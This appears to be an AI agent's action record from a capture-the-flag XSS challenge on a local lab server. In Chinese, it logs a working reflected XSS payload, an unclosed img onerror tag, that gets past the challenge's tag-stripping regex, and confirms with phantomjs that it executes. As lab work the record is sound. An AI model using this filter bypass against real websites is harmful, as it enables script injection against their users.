# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"curl -s \"http://127.0.0.1:5000/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)\"; echo http://localhost:5000/static/probe1.html | QT_QPA_PLATFORM=phantom phantomjs check.js","evidence_content":"主体: http://127.0.0.1:32959/page 的 name 查询参数（Dalgona xss22 关卡，源码 /python-docker/app.py）。\n动作: GET /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27) ；并做对照 \u003cb\u003eboldprobe\u003c/b\u003e、\u003cscript\u003ealert('XSS')\u003c/script\u003e、\u003cScRiPt\u003e...、\u003cscr\u003cscript\u003eipt\u003e。\n观测: 过滤规则源码为 r'\u003c(?!body\\b)[^\u003e]+\u003e' 且 re.IGNORECASE|re.DOTALL，删除除 body 外的所有完整标签：\u003cb\u003e/\u003cscript\u003e/\u003cScRiPt\u003e 均只剩文本，嵌套样例输出 ipt\u003ealert('XSS')；而输入不含 '\u003e' 的未闭合 \u003cimg src=x onerror=alert('XSS') 被原样反射到 form 内（响应含 \u003cimg src=x onerror=alert('XSS')，状态 200，body 939 字节），后续模板 \u003c/form\u003e 的 '\u003e' 闭合该标签。\n验证: 将真实响应保存为 /python-docker/static/probe1.html 后用镜像内 phantomjs 2.1.1 + 官方 check.js 渲染，stdout 输出 \"XSS\"，确认 alert('XSS') 被执行。\n控制含义: name 参数存在反射型 XSS，且过滤可用\"省略标签闭合 '\u003e'\"绕过；alert('XSS') 与目标要求的字符串一致。","evidence_id":"xss_page_name_filter_bypass","identifier":"evidence_xss_reflected","tool_name":"bash"}
```

